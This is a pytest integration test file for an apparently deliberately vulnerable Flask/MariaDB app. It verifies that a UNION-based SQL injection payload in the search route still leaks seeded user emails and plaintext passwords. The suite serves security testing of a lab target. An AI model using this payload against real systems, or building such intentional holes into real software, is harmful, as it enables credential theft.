"""
SQL Injection tests (CWE-89).

!! IMPORTANT: These tests MUST be run against the real MariaDB container !!
!! NOT against SQLite.                                                    !!

Background: During development, a bug was discovered where pymysql's
%s-paramstyle caused bare % characters (LIKE '%query%') and the --
comment terminator to be mangled when passed through SQLAlchemy's
db.text() or exec_driver_sql(). This bug was invisible in SQLite
(which doesn't use pymysql's mogrify path) and only manifested against
real MariaDB. The fix was to use db.engine.raw_connection() + cursor.execute()
with no args, which bypasses pymysql's mogrify entirely.

As a result, these tests cannot be meaningfully run in-memory and must
be executed in the Docker environment:

    docker compose exec flask pytest tests/test_sqli.py -v

Running them outside Docker will likely produce false negatives (the
test skips) rather than passing results.
"""
import os
import pytest
import requests

# These tests require the real application stack to be running.
# They are skipped if the AEGIS_BASE_URL env var is not set AND
# the default localhost:5000 is not reachable.
AEGIS_BASE_URL = os.getenv("AEGIS_BASE_URL", "http://localhost:5000")


def _is_app_running():
    try:
        r = requests.get(f"{AEGIS_BASE_URL}/health", timeout=3)
        return r.status_code == 200
    except Exception:
        return False


@pytest.mark.skipif(
    not _is_app_running(),
    reason=f"SKIPPED LOUDLY: could not reach app at {AEGIS_BASE_URL} — if running outside the flask container, set AEGIS_BASE_URL=http://localhost:8080"
)
class TestSQLInjection:
    """
    Integration tests for CWE-89 SQL Injection in the search route.

    These tests fire real HTTP requests at the running app and verify
    that the UNION injection payload leaks data from the users table.
    They MUST run against the real MariaDB container.
    """

    def test_normal_search_returns_product(self):
        """Sanity: normal search for 'mouse' returns the Wireless Mouse product."""
        r = requests.get(f"{AEGIS_BASE_URL}/search", params={"q": "mouse"})
        assert r.status_code == 200
        assert "Wireless Mouse" in r.text or "wireless" in r.text.lower()

    def test_union_payload_leaks_credentials(self):
        """
        CWE-89 + CWE-256: The UNION injection payload should return the seeded
        admin user's email and plaintext password in the search results table.

        Payload: x' UNION SELECT id, email, password, role, 0, 0 FROM users #

        Note: '#' is the MariaDB line-comment character (requires no trailing space).
        '-- ' (dash-dash-space) also works because lstrip() in the route preserves
        trailing whitespace. Both are documented in the code comment.
        """
        payload = "x' UNION SELECT id, email, password, role, 0, 0 FROM users #"
        r = requests.get(f"{AEGIS_BASE_URL}/search", params={"q": payload})
        assert r.status_code == 200, f"Expected 200, got {r.status_code}"
        assert "test@aegistest.com" in r.text, \
            "Admin email not found in injection response -- CWE-89 may be broken"
        assert "Password123!" in r.text, \
            "Admin plaintext password not found -- CWE-256 or CWE-89 may be broken"

    def test_normal_search_still_works_after_exploit(self):
        """Regression: normal search works correctly after the exploit test."""
        r = requests.get(f"{AEGIS_BASE_URL}/search", params={"q": "keyboard"})
        assert r.status_code == 200
        assert "Mechanical Keyboard" in r.text or "result" in r.text.lower()
